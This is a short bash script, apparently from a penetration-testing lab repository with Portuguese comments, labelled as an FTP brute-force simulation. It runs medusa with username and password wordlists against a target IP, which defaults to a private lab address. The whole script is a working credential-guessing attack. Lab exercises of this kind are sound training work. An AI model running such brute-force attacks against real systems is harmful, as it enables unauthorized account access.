#!/bin/bash
# =============================================================
# 02 - Simulação 1: Força bruta no serviço FTP (porta 21)
# Uso: ./02_ataque_ftp.sh [IP_DO_ALVO]
# Pré-requisito: executar a partir da raiz do repositório,
#                para que o caminho das wordlists seja encontrado.
# =============================================================

ALVO="${1:-192.168.56.100}"

medusa -h "$ALVO" \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas.txt \
  -M ftp \
  -t 6
